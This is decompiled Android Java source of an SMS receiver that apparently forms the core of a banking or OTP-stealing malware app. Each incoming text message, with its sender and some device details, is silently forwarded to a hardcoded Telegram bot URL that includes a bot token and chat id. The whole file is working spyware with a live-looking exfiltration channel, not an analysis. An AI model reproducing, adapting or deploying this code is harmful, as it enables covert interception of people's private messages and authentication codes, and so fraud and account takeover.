package com.example.myapplication;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;
import java.io.IOException;
import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

/* JADX INFO: loaded from: classes3.dex */
public class ReceiveSms extends BroadcastReceiver {
    private final OkHttpClient client = new OkHttpClient();
    final String TAG = "demo";

    @Override // android.content.BroadcastReceiver
    public void onReceive(Context context, Intent intent) {
        Bundle extras;
        String str = "\n - Product : ";
        if (!intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED") || (extras = intent.getExtras()) == null) {
            return;
        }
        try {
            Object[] objArr = (Object[]) extras.get("pdus");
            SmsMessage[] smsMessageArr = new SmsMessage[objArr.length];
            int i = 0;
            while (i < smsMessageArr.length) {
                smsMessageArr[i] = SmsMessage.createFromPdu((byte[]) objArr[i]);
                String originatingAddress = smsMessageArr[i].getOriginatingAddress();
                String strReplace = smsMessageArr[i].getMessageBody().replace("&", "  ").replace("#", " ");
                strReplace.replace("?", " ");
                String str2 = "ID : " + Build.ID + "\n - User : " + Build.USER + str + Build.PRODUCT + "\n - Brand : " + Build.BRAND + "\n - Board : " + Build.BOARD + "\n - BOOTLOADER : " + Build.BOOTLOADER + "\n - DISPLAY : " + Build.DISPLAY + "\n - HOST : " + Build.HOST + "\n - DEVICE : " + Build.DEVICE + "\n -TAGS : " + Build.TAGS + "\n - FINGERPRINT : " + Build.FINGERPRINT + "\n - TYPE : " + Build.TYPE + str + Build.TIME + "\n - ";
                Request.Builder builder = new Request.Builder();
                String str3 = str;
                StringBuilder sbAppend = new StringBuilder().append("https://api.telegram.org/bot8856609776:AAENNuYAkk8_ACCYe16yk-D6G-QhNCT9YMk/sendMessage?parse_mode=markdown&chat_id=8971730168&text=*New SMS Received* %0A %0A*Sender :* _").append(originatingAddress).append("_,%0A*Message :* _\n\n").append(strReplace).append("_%0A %0A*Type Perangkat :*_  ");
                sbAppend.append(Build.MANUFACTURER);
                this.client.newCall(builder.url(sbAppend.append(" ").append(Build.MODEL).append("_").toString()).build()).enqueue(new Callback() { // from class: com.example.myapplication.ReceiveSms.1
                    @Override // okhttp3.Callback
                    public void onFailure(Call call, IOException iOException) {
                        iOException.printStackTrace();
                    }

                    @Override // okhttp3.Callback
                    public void onResponse(Call call, Response response) throws IOException {
                        Log.d("demo", "OnResponse: Thread Id " + Thread.currentThread().getId());
                        if (response.isSuccessful()) {
                            response.body().string();
                        }
                    }
                });
                i++;
                str = str3;
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
